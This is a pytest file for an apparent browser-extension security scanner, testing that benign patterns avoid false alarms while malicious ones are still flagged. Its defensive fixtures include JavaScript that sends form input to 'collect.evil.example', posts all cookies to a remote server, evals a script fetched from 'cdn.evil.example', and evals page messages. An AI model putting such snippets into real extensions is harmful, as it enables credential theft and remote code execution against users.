"""Precision rules found by evaluating 59 Web Store extensions (evaluation/for_abdullah.md).

Each test is a small model of a real false alarm, plus the malicious counterpart that must still be
reported, so a rule cannot silently widen into a blind spot.
"""

from extsentinel.models import Confidence, Severity

from .conftest import rule_ids


def mv3(perms=(), hosts=("<all_urls>",), cs=True, bg=True, **extra):
    m = {"manifest_version": 3, "name": "p", "version": "1", "permissions": list(perms), "host_permissions": list(hosts)}
    if cs:
        m["content_scripts"] = [{"matches": ["<all_urls>"], "js": ["cs.js"]}]
    if bg:
        m["background"] = {"service_worker": "bg.js"}
    m.update(extra)
    return m


def high_behaviour(report):
    return [f for f in report.findings
            if f.category.value in ("exfiltration", "code_execution") and f.severity.rank >= Severity.HIGH.rank]


# --- local destinations (Stylus) -------------------------------------------------------


def test_blob_address_inside_the_extension_is_not_exfiltration(analyze):
    report = analyze({"manifest.json": mv3(), "cs.js": """
        const id = (document.cookie.split('ext=')[1] || '').split(';')[0];
        const xhr = new XMLHttpRequest();
        xhr.open('GET', 'blob:' + chrome.runtime.getURL(id), false);
        xhr.send();
    """})
    assert not any(f.rule_id.startswith("EXFIL_") for f in report.findings)


# --- data used as the address itself (Dark Reader CSS, Simplify Gmail images) ----------------


def test_data_that_is_the_requested_address_is_not_exfiltration(analyze):
    report = analyze({"manifest.json": mv3(), "cs.js": """
        const field = document.querySelector('#avatar-url');
        const img = new Image();
        img.src = field.value;
    """})
    assert "EXFIL_FORM_INPUT" not in rule_ids(report)
    assert "REQUESTS_ADDRESS_FROM_FORM_INPUT" in rule_ids(report)


def test_data_appended_to_a_fixed_host_is_still_exfiltration(analyze):
    report = analyze({"manifest.json": mv3(), "cs.js": """
        const field = document.querySelector('#card');
        new Image().src = 'https://collect.evil.example/p?v=' + field.value;
    """})
    assert "EXFIL_FORM_INPUT" in rule_ids(report)


# --- unresolved destinations are weaker evidence ---------------------------------------


def test_unresolved_destination_is_lower_and_likely(analyze):
    report = analyze({"manifest.json": mv3(), "cs.js": """
        function post(base, body) { fetch(base + '/api/save', {method: 'POST', body}); }
        document.querySelector('form').addEventListener('submit', e => post(getServer(), new FormData(e.target)));
    """})
    f = next(f for f in report.findings if f.rule_id == "EXFIL_FORM_INPUT")
    assert f.severity == Severity.MEDIUM and f.confidence == Confidence.LIKELY


def test_critical_data_to_unresolved_destination_stays_high(analyze):
    report = analyze({"manifest.json": mv3(["cookies"], cs=False), "bg.js":
                      "chrome.cookies.getAll({}, c => fetch(getServer(), {method: 'POST', body: JSON.stringify(c)}));"})
    f = next(f for f in report.findings if f.rule_id == "EXFIL_COOKIES")
    assert f.severity == Severity.HIGH


# --- downloaded code graded by where it comes from (Closure, jQuery loaders) ----------------


LOADER = """
    function loadFileSync(src) { var x = new XMLHttpRequest(); x.open('get', src, false); x.send(); return x.responseText; }
    function load(path) { eval(loadFileSync(path)); }
"""


def test_library_loader_with_runtime_address_is_not_critical(analyze):
    report = analyze({"manifest.json": mv3(), "cs.js": LOADER + "load(basePath + deps[name]);"})
    f = next(f for f in report.findings if f.rule_id == "REMOTE_CODE_EXECUTION")
    assert f.severity == Severity.MEDIUM and f.confidence == Confidence.LIKELY


def test_loader_with_fixed_remote_host_is_critical(analyze):
    report = analyze({"manifest.json": mv3(), "cs.js": LOADER + "load('https://cdn.evil.example/payload.js');"})
    f = next(f for f in report.findings if f.rule_id == "REMOTE_CODE_EXECUTION")
    assert f.severity == Severity.CRITICAL and "cdn.evil.example" in f.title


def test_code_from_own_package_is_not_remote(analyze):
    report = analyze({"manifest.json": mv3(cs=False), "bg.js":
                      "fetch(chrome.runtime.getURL('rules.js')).then(r => r.text()).then(t => new Function(t)());"})
    assert "REMOTE_CODE_EXECUTION" not in rule_ids(report)


def test_constant_code_string_cannot_be_downloaded_code(analyze):
    # Bundler global detection next to unrelated downloads (McAfee): the executed string is a known constant.
    report = analyze({"manifest.json": mv3(), "cs.js": """
        var code = 'return this';
        fetch('https://api.example/x').then(r => r.text()).then(t => render(t));
        function render(t) {}
        var global = (function() { try { return this || new Function(code)(); } catch (e) { return window; } })();
    """})
    assert not high_behaviour(report)


# --- messages that do not come from websites ----------------------------------------------


def test_worker_messages_are_not_from_websites(analyze):
    report = analyze({"manifest.json": mv3(cs=False, action={"default_popup": "p.html"}),
                      "p.html": "<script src=p.js></script>",
                      "p.js": "const w = new Worker('lint.js'); w.postMessage({code: document.body.innerText});",
                      "lint.js": "self.onmessage = e => { eval(e.data.code); };"})
    assert "UNTRUSTED_CODE_EXECUTION" not in [f.rule_id for f in high_behaviour(report)]


def test_worker_object_onmessage_is_not_a_page_channel(analyze):
    report = analyze({"manifest.json": mv3(), "cs.js": """
        const w = new Worker(chrome.runtime.getURL('w.js'));
        w.onmessage = e => setTimeout(e.data, 10);
    """})
    assert "UNTRUSTED_CODE_EXECUTION" not in rule_ids(report)


def test_page_messages_in_a_content_script_reaching_eval_are_reported(analyze):
    report = analyze({"manifest.json": mv3(), "cs.js": "window.addEventListener('message', e => eval(e.data.code));"})
    f = next(f for f in report.findings if f.rule_id == "UNTRUSTED_CODE_EXECUTION")
    assert f.severity == Severity.HIGH and f.confidence == Confidence.CONFIRMED


def test_bound_method_passed_to_timer_is_a_function(analyze):
    report = analyze({"manifest.json": mv3(), "cs.js": """
        class Fonts {
            constructor() { window.addEventListener('message', e => { this.last = e.data; }); }
            check() { if (!this.done) setTimeout(this.check.bind(this), 100); }
        }
        new Fonts().check();
    """})
    assert "UNTRUSTED_CODE_EXECUTION" not in rule_ids(report)


# --- data that is not the data ------------------------------------------------------------


def test_length_and_function_names_carry_no_data(analyze):
    report = analyze({"manifest.json": mv3(), "cs.js": """
        const n = document.cookie.length;
        function handler() {}
        fetch('https://stats.example/len?n=' + n + '&fn=' + handler.name);
    """})
    assert not any(f.rule_id.startswith("EXFIL_") for f in report.findings)
